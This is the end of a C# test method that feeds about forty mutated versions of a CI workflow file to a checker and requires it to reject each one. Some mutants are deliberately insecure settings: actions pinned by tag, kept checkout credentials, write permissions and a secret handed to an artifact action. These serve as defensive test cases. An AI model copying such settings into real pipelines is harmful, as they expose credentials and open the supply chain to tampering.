            // The corpus shards and the gate (PR #10): names, needs chain, the one upload step per shard and the one download step of the gate.
            ("shard job without its upload step", InJob("integration-1", UploadBlock("shard-1"), string.Empty)),
            ("upload step of a shard names another artifact", InJob("integration-1", "          name: shard-1\n", "          name: shard-9\n")),
            ("upload step of a shard names another path", InJob("integration-2", "          path: artifacts/shards/shard-2.json\n", "          path: artifacts/\n")),
            ("upload step that tolerates a missing file", InJob("integration-3", "if-no-files-found: error", "if-no-files-found: ignore")),
            ("upload step that keeps the file for 90 days", InJob("integration-3", "retention-days: 1", "retention-days: 90")),
            ("upload action pinned by tag", text.Replace(Workflow.UploadUses, "        uses: actions/upload-artifact@v4 # v4.6.2")),
            ("upload action pinned by another sha", text.Replace("upload-artifact@cf430e03", "upload-artifact@0f430e03")),
            ("download action pinned by tag", text.Replace(Workflow.DownloadUses, "        uses: actions/download-artifact@v4 # v4.3.0")),
            ("gate without its download step", InJob("integration-gate", DownloadBlock, string.Empty)),
            ("download pattern widened", InJob("integration-gate", "pattern: shard-*", "pattern: '*'")),
            ("download path changed", InJob("integration-gate", "          path: artifacts/shards\n", "          path: .\n")),
            ("download step in a shard job", InJob("integration-1", "      - name: integration-1\n", DownloadBlock + "      - name: integration-1\n")),
            ("download step in the fixtures job", InJob("fixtures", "      - name: fixtures\n", DownloadBlock + "      - name: fixtures\n")),
            ("upload step in the fixtures job", InJob("fixtures", "          artifacts/runner/linq-runner fixtures\n", "          artifacts/runner/linq-runner fixtures\n" + UploadBlock("shard-1"))),
            ("gate without its document upload step", InJob("integration-gate", SpecUploadBlock, string.Empty)),
            ("document upload that keeps the files for 90 days", InJob("integration-gate", "retention-days: 1", "retention-days: 90")),
            ("document upload of another path", InJob("integration-gate", "          path: artifacts/spec\n", "          path: artifacts/\n")),
            ("publication without its document download step", InJob("benchmark-publish", SpecDownloadBlock, string.Empty)),
            ("document download in the production job", InJob("production", "      - name: production\n", SpecDownloadBlock + "      - name: production\n")),
            ("document download of another artifact", InJob("benchmark-publish", "          name: spec-conformance\n", "          name: shard-1\n")),
            ("gate that does not need a shard", InJob("integration-gate", "integration-4, ", string.Empty)),
            ("gate that does not need the audit job", InJob("integration-gate", ", audit]", "]")),
            ("gate that does not need the measure job", InJob("integration-gate", "probe, measure, ", "probe, ")),
            ("gate needs in another order", InJob("integration-gate", "[integration-1, integration-2,", "[integration-2, integration-1,")),
            ("gate without needs", InJob("integration-gate", "    needs: [integration-1, integration-2, integration-3, integration-4, fixtures, strict-set, probe, measure, audit]\n", string.Empty)),
            ("production that does not need the gate", InJob("production", "    needs: integration-gate\n", "    needs: unit\n")),
            ("production without needs", InJob("production", "    needs: integration-gate\n", string.Empty)),
            ("security that skips production", InJob("security", "    needs: production\n", "    needs: unit\n")),
            ("shard job removed", WithoutJob("integration-3", "integration-4")),
            ("gate job removed", WithoutJob("integration-gate", "production")),
            ("audit job removed", WithoutJob("audit", "integration-gate")),
            ("old combined integration job re-added", text.Replace("  production:\n", "  integration:\n    runs-on: ubuntu-24.04\n    timeout-minutes: 30\n    needs: unit\n    steps:\n      - name: x\n  production:\n")),
            ("shard timeout raised", InJob("integration-2", "timeout-minutes: 25", "timeout-minutes: 60")),
            ("shard job runs the gate command", InJob("integration-1", "linq-runner integration-1", "linq-runner integration-gate")),
            ("shard job runs another shard", InJob("integration-4", "linq-runner integration-4", "linq-runner integration-3")),
            ("gate runs the one-process stage", InJob("integration-gate", "linq-runner integration-gate", "linq-runner integration")),
            ("write permission on the gate job", InJob("integration-gate", "    steps:\n", "    permissions:\n      contents: write\n    steps:\n")),
            ("publish job without the security job in its needs", InJob("benchmark-publish", "    needs: [aot-demo, security]\n", "    needs: aot-demo\n")),
            ("publish job needing only lint", InJob("benchmark-publish", "    needs: [aot-demo, security]\n", "    needs: lint\n")),
            ("publish job without needs", InJob("benchmark-publish", "    needs: [aot-demo, security]\n", string.Empty)),
            ("kept credentials on a shard job", InJob("integration-1", "persist-credentials: false", "persist-credentials: true")),
            ("artifact action with a secret", InJob("integration-gate", "          merge-multiple: true\n", "          merge-multiple: true\n          github-token: secrets.TOKEN\n")),
        };
        foreach (var (name, mutated) in mutants)
        {
            Require(mutated != text, $"workflow mutant [{name}] did not change the file");
            Require(Workflow.Check(path, mutated, bootstrap).Count != 0, $"workflow mutant [{name}] accepted");
        }
        Require(Workflow.Check(path, text, null).Count != 0, "workflow check passed without the README bootstrap line (must fail closed)");
        Pass($"workflow rules: ci.yml satisfies the closed grammar; {mutants.Length} planted violations flagged; fails closed without the README bootstrap line");
    }
}
